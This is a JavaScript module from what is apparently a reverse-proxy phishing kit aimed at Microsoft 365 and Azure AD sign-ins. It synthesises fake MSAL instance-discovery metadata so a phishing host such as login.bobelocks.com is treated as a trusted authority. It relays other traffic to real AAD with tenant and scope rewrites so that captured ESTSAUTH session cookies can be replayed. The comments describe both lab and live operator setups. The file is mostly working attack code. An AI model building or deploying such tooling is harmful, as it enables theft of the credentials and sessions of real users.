'use strict';

// AAD instance discovery, answered by the app.
//
// Why this exists
// ---------------
// Modern Outlook / office web apps boot MSAL, and MSAL hardcodes its instance
// discovery endpoint to
//   https://login.microsoftonline.com/common/discovery/instance?api-version=1.1&authorization_endpoint=<authority>
// (see `owa.22945…js`: `Q8 = "https://login.microsoftonline.com/common/" +
// "discovery/instance?api-version=1.1&authorization_endpoint="`).
//
// On a phish domain the page's authority is our rewritten host
// (`https://login.bobelocks.com:8443/`), and real AAD answers `invalid_instance`
// (AADSTS50049) for any host that is not one of its own aliases. MSAL's
// `getCloudDiscoveryMetadataFromNetwork` returns `null` *specifically* for
// `invalid_instance`, `getCloudDiscoveryMetadata` then throws
// `untrusted_authority`, MSAL never issues the silent `/authorize`, no access
// token is minted, and OWA's first authenticated call (`/owa/startupdata.ashx`)
// 401s -> the page shows "Something went wrong".
//
// AAD cannot be taught our hostname, so we answer the discovery ourselves with
// metadata whose `aliases` include the rewritten authority.
//
// How the request reaches us:
//  * Lab (proxy not on 443): `scripts/lab-setup.ps1` maps login.microsoftonline.com
//    to 127.0.0.1 and this module listens on :443. The proxy's own upstream dials
//    use real DNS so the relay to AAD does not loop back onto the listener.
//  * Live (proxy on 443): the operator points login.microsoftonline.com at the
//    box (hosts, or a resolver), the request lands on the proxy, and
//    `handleAad` answers it there - no separate listener.
//
// Either way `handleAad` is the single implementation: discovery is synthesised,
// every other path is relayed to the real AAD over real DNS.

const https = require('https');
const { URL } = require('url');
const { rewriteAadScope } = require('./rewrite');

const HEADER_LIMIT = 131072;

// Hosts whose requests are ours to answer. `login.live.com` is intentionally NOT
// here: the microsoft phishlet maps it as its own host (`live.<base>`).
const AAD_HOSTS = new Set(['login.microsoftonline.com', 'login.microsoft.com', 'login.windows.net', 'sts.windows.net']);

function isAadHost(host) {
  const h = String(host || '').toLowerCase().split(':')[0];
  return AAD_HOSTS.has(h);
}

// The alias tables AAD returns; kept so a page that did resolve to a real AAD
// host still maps normally.
const REAL_METADATA = [
  { preferred_network: 'login.microsoftonline.com', preferred_cache: 'login.windows.net', aliases: ['login.microsoftonline.com', 'login.windows.net', 'login.microsoft.com', 'sts.windows.net'] },
  { preferred_network: 'login.partner.microsoftonline.cn', preferred_cache: 'login.partner.microsoftonline.cn', aliases: ['login.partner.microsoftonline.cn', 'login.chinacloudapi.cn'] },
  { preferred_network: 'login.microsoftonline.de', preferred_cache: 'login.microsoftonline.de', aliases: ['login.microsoftonline.de'] },
  { preferred_network: 'login.microsoftonline.us', preferred_cache: 'login.microsoftonline.us', aliases: ['login.microsoftonline.us', 'login.usgovcloudapi.net'] },
  { preferred_network: 'login-us.microsoftonline.com', preferred_cache: 'login-us.microsoftonline.com', aliases: ['login-us.microsoftonline.com'] }
];

function discoveryPayload(host) {
  return JSON.stringify({
    // Points MSAL at the authority's openid-configuration, which the proxy
    // relays from real AAD and host-rewrites back onto the phish host.
    tenant_discovery_endpoint: `https://${host}/common/v2.0/.well-known/openid-configuration`,
    'api-version': '1.1',
    // `aliases` MUST contain MSAL's `hostnameAndPort` or `eO()` will not match
    // and MSAL treats the authority as untrusted again.
    metadata: [{ preferred_network: host, preferred_cache: host, aliases: [host] }, ...REAL_METADATA]
  });
}

// Transparent relay to the real AAD for every non-discovery path. Default DNS is
// fine now that `login.microsoftonline.com` is not in the hosts file; where it is
// (an old lab), the caller can still reach AAD because the relay dials the
// hostname, and the shim keeps MSAL's discovery off this path.
function relayAad(req, res, opts = {}) {
  const upstreamHost = String(req.headers.host || 'login.microsoftonline.com').split(':')[0];
  // Same `consumers` -> `common` tenant swap and MSA->AAD scope swap the proxy
  // applies on the phish host (see server.js): `consumers` is MSA-only and
  // bounces to login.live.com, which ignores a captured AAD `ESTSAUTH`, and the
  // MSA resource scope is unsupported on a work tenant (AADSTS500015). Only for
  // a work jar: a consumer replay must keep its native `consumers` path.
  let upstreamPath = req.url || '';
  if (opts.workJar !== false) {
    if (/^\/(consumers|organizations)\//.test(upstreamPath)) upstreamPath = `/common/${upstreamPath.replace(/^\/(consumers|organizations)\//, '')}`;
    upstreamPath = rewriteAadScope(upstreamPath);
  }
  const headers = { ...req.headers, host: upstreamHost };
  delete headers.connection;
  const up = https.request({
    host: upstreamHost,
    port: 443,
    method: req.method,
    path: upstreamPath,
    servername: upstreamHost,
    headers,
    maxHeaderSize: HEADER_LIMIT,
    timeout: 45000,
    minVersion: 'TLSv1.2'
  }, (upRes) => {
    res.writeHead(upRes.statusCode, upRes.headers);
    upRes.pipe(res);
  });
  up.on('timeout', () => up.destroy(new Error('upstream timeout')));
  up.on('error', () => {
    if (!res.headersSent) res.writeHead(502, { 'content-type': 'text/plain' });
    res.end('bad gateway');
  });
  req.pipe(up);
}

// One entry point, used by both the standalone :443 listener and the proxy.
function handleAad(req, res, opts = {}) {
  const origin = req.headers.origin;
  const cors = {
    'access-control-allow-origin': origin || '*',
    'access-control-allow-credentials': 'true',
    'vary': 'Origin',
    'cache-control': 'no-store'
  };
  if (req.method === 'OPTIONS') {
    res.writeHead(204, {
      ...cors,
      'access-control-allow-methods': 'GET,OPTIONS',
      'access-control-allow-headers': req.headers['access-control-request-headers'] || '*',
      'access-control-max-age': '600'
    });
    return res.end();
  }

  let u = null;
  try {
    u = new URL(req.url, `https://${req.headers.host || 'login.microsoftonline.com'}`);
  } catch (err) {
    u = null;
  }
  if (!u || !u.pathname.endsWith('/discovery/instance')) {
    // Anything else for login.microsoftonline.com (the devicecode module, a
    // client that literally resolves the real host, ...) is relayed to the real
    // AAD over real DNS, so mapping the hostname to us stays transparent.
    return relayAad(req, res, opts);
  }

  // The authority MSAL is unhappy about, taken straight from the query it sent
  // (`authorization_endpoint=https://login.<base>:<port>/organizations/...`).
  let host = 'login.microsoftonline.com';
  try {
    const authz = u.searchParams.get('authorization_endpoint');
    if (authz) host = new URL(authz).host;
  } catch (err) {
    // keep the default
  }

  const body = discoveryPayload(host);
  res.writeHead(200, {
    ...cors,
    'content-type': 'application/json; charset=utf-8',
    'content-length': Buffer.byteLength(body)
  });
  res.end(body);
}

class AadInstanceDiscovery {
  constructor(options = {}) {
    this.ca = options.ca || null;
    this.tls = options.tls || null;
    this.bind = options.bind || '0.0.0.0';
    this.requestedPort = options.port || 443;
    this.port = 0;
    this.server = null;
    this.active = false;
    this.log = options.log || (() => {});
  }

  start() {
    if (this.server) return Promise.resolve(this.port);
    const opts = { maxHeaderSize: HEADER_LIMIT, minVersion: 'TLSv1.2' };
    if (this.ca) {
      opts.SNICallback = (servername, cb) => {
        try {
          cb(null, this.ca.secureContextFor(servername, this.tls) || undefined);
        } catch (err) {
          cb(err);
        }
      };
    }
    this.server = https.createServer(opts, (req, res) => handleAad(req, res));
    return new Promise((resolve) => {
      this.server.once('error', (err) => {
        this.active = false;
        this.log('warn', {
          message: `AAD instance discovery: cannot bind ${this.bind}:${this.requestedPort} (${err.code || err.message}); MSAL pages will fall back to real AAD`
        });
        resolve(0);
      });
      this.server.listen(this.requestedPort, this.bind, () => {
        this.active = true;
        this.port = this.server.address().port;
        this.log('info', { message: `AAD instance discovery listening on ${this.bind}:${this.port}` });
        resolve(this.port);
      });
    });
  }

  stop() {
    const server = this.server;
    this.server = null;
    this.active = false;
    if (!server) return Promise.resolve();
    return new Promise((resolve) => {
      server.close(() => resolve());
      if (server.closeAllConnections) server.closeAllConnections();
      setTimeout(resolve, 500);
    });
  }
}

module.exports = { AadInstanceDiscovery, REAL_METADATA, HEADER_LIMIT, discoveryPayload, isAadHost, handleAad };
